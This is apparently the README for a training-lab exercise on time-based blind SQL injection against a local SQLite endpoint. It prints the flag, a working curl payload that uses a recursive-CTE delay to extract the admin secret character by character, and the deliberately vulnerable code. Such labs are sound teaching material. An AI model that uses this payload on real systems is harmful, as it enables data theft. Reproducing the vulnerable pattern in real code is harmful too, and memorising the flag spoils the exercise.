# SQL Injection (Blind) — Medium

**Category:** 06-injection
**Flag:** `FLAG{sqli_blind_medium_ok}`

## Objective

The response is always `{"status":"checked"}` now — no boolean to
read. SQLite has no `SLEEP()`, but a recursive CTE computing millions
of rows takes real time, and you control whether it runs.

## Run

```bash
./run.sh   # port 14102
```

## Curl

```bash
# slow if the condition is TRUE, fast if FALSE
time curl -s -G http://localhost:14102/api/users/check \
  --data-urlencode "username=x' OR (CASE WHEN (SELECT substr(secret,1,1) FROM users WHERE username='admin')='F' THEN (WITH RECURSIVE cnt(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM cnt WHERE x<3000000) SELECT count(*) FROM cnt) ELSE 0 END)=0 -- "
```

Expect roughly 1+ second for a true condition, a few milliseconds for
false. Swap the comparison character and extract the flag one
character at a time, same approach as the easy tier's script but timed
instead of read from the body.

## The Bug

```js
db.exec(query);        // 🚨 result discarded, but the query still RUNS
res.json({ status: 'checked' });  // identical response either way
```

The boolean leak from easy is gone. The timing leak was never
addressed, because SQLite genuinely has no sleep function to search
for and block — the "obvious" fix doesn't apply here.
